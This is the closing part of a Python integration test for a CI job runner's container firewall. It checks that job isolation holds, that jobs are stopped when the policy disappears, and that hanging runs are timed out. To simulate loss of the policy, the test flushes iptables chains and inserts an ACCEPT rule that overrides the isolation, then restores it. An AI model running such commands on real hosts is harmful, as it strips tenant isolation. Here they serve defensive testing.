    ok("lifecycle: removing the policy is refused while job containers run", rm.returncode != 0 and "refusing" in rm.stderr, rm.stdout + rm.stderr)
    time.sleep(0.5); h2 = last("bny-x-a", "HITS") or ["?"]
    ok("lifecycle: and the policy is still in force afterwards", int(h2[0]) == 0 and "BNY-JOBS-" in sh("iptables", "-S", "DOCKER-USER").stdout, h2)
    # control: a remove-then-install (the old behaviour) leaves a window the prober does see
    sh("iptables", "-F", "DOCKER-USER"); time.sleep(0.4); sh(FW, *XARGS); time.sleep(0.4)
    h3 = last("bny-x-a", "HITS") or ["0"]
    ok("lifecycle control: a 0.4 s gap without the policy is caught by the same prober", int(h3[0]) > 0, h3)
    unit = (ROOT / "deploy/systemd/bunyaad-runner-firewall.service").read_text()
    ok("lifecycle: the boot service never removes rules on stop or restart (no ExecStop)", not re.search(r"^ExecStop", unit, re.M), unit)
    for n in ("bny-x-a", "bny-x-b", "bny-x-api"): sh("docker", "rm", "-f", n, check=False)
    sh(FW, "--remove", "--stop-jobs"); sh("docker", "network", "rm", NET_X, check=False)
    sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")

    # two real jobs running under the real orchestrator; then the policy goes away, or is overridden
    LONG = 'resource "terraform_data" "long" {\n  provisioner "local-exec" {\n    command = "for i in $(seq 1 150); do sleep 1; done"\n  }\n}\n'
    F, G = tenant("isof", {"main.tf": LONG}), tenant("isog", {"main.tf": LONG})
    def orchestrator():
        return subprocess.Popen(["node", "dist/runner-orchestrator.js"], cwd=API_DIR, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                                env={**oenv, "RUNNER_CONCURRENCY": "2", "POLICY_RECHECK_SEC": "3", "POLICY_WATCH_SEC": "5", "JOB_POLICY_WATCH_SEC": "4"})
    def two_running(*runs):
        t0 = time.time()
        while time.time() - t0 < 150:
            jobs = [c for c in jobs_left().split() if c]
            if len(jobs) == 2 and all(T["get"](r)["run"]["status"] == "running" and T["get"](r)["run"].get("phase") == "apply" for T, r in runs): return True
            time.sleep(1)
        return False
    def gone_and_failed(*runs, secs=60):
        t0 = time.time()
        while time.time() - t0 < secs:
            st = [T["get"](r)["run"] for T, r in runs]
            if not jobs_left() and all(x["status"] == "failed" for x in st): return time.time() - t0, st
            time.sleep(0.5)
        return None, [T["get"](r)["run"] for T, r in runs]
    def stop(p):
        p.send_signal(signal.SIGTERM)
        try: return p.communicate(timeout=60)[0]
        except subprocess.TimeoutExpired: p.kill(); return p.communicate()[0]
    for label, breaker, fixer in [
        ("policy removed (rules flushed by hand)",
         lambda: [sh("iptables", "-F", "DOCKER-USER")] + [sh("bash", "-c", "iptables " + l.replace("-A ", "-D ", 1)) for l in sh("iptables", "-S", "INPUT").stdout.splitlines() if "bunyaad-jobs" in l],
         lambda: sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")),
        ("a higher-priority ACCEPT for job-to-job traffic (FORWARD, above Docker and our chain)",
         lambda: sh("iptables", "-I", "FORWARD", "1", "-s", JOBS, "-d", JOBS, "-j", "ACCEPT"),
         lambda: sh("iptables", "-D", "FORWARD", "-s", JOBS, "-d", JOBS, "-j", "ACCEPT")),
    ]:
        o = orchestrator()
        rf, rg = F["new_run"](), G["new_run"]()
        up = two_running((F, rf), (G, rg))
        ok(f"policy lost [{label}]: two jobs are running first", up, (F["get"](rf)["run"]["status"], G["get"](rg)["run"]["status"], jobs_left()))
        t0 = time.time(); breaker()
        took, st = gone_and_failed((F, rf), (G, rg))
        # a job whose agent was still in its start-up check reports "not in place": also stopped, no customer code
        ok(f"policy lost [{label}]: both running jobs are stopped and failed (took {took and round(took, 1)} s)",
           took is not None and all(re.search(r"network policy (was lost|not in place)", (x.get("summary") or {}).get("error", "")) for x in st), [(x["status"], x.get("summary")) for x in st])
        # (staging: the killed apply's dev state lock is released by the worker's reaper, which this test does not run)
        rn = F["new_run"]("plan", "staging")
        s_new = wait(F, rn, {"running", "succeeded", "failed"}, 20)
        ok(f"policy lost [{label}]: nothing new is claimed", s_new == "queued" and not jobs_left(), s_new)
        fixer()
        ok(f"policy back [{label}]: claims resume", wait(F, rn, {"succeeded", "failed"}, 120) == "succeeded", F["get"](rn)["run"]["status"])
        out = stop(o)
        ok(f"policy lost [{label}]: the orchestrator says why", "policy" in out and ("lost" in out or "not in place" in out), out[-500:])
        sh(FW, JOBS, SUBNET, BRIDGE, API_IP, "8080")

    # 6. timeout
    hang = {"main.tf": 'resource "terraform_data" "hang" {\n  provisioner "local-exec" {\n    command = "sleep 600"\n  }\n}\n'}
    H = tenant("isoh", hang)
    rh = H["new_run"]()
    orch(1); t0 = time.time(); orch(1, {"RUN_TIMEOUT_MIN": "0.2", "JOB_GRACE_MIN": "0.3"})
    st = H["get"](rh)["run"]
    ok("a hanging run is stopped at its deadline and marked failed", st["status"] == "failed" and time.time() - t0 < 120, (st["status"], st.get("summary")))
    ok("no job container left behind after a timeout", jobs_left() == "")
    host_listener.terminate()

try:
    main()
finally:
    cleanup()
print(len(fails), "failed")
sys.exit(1 if fails else 0)
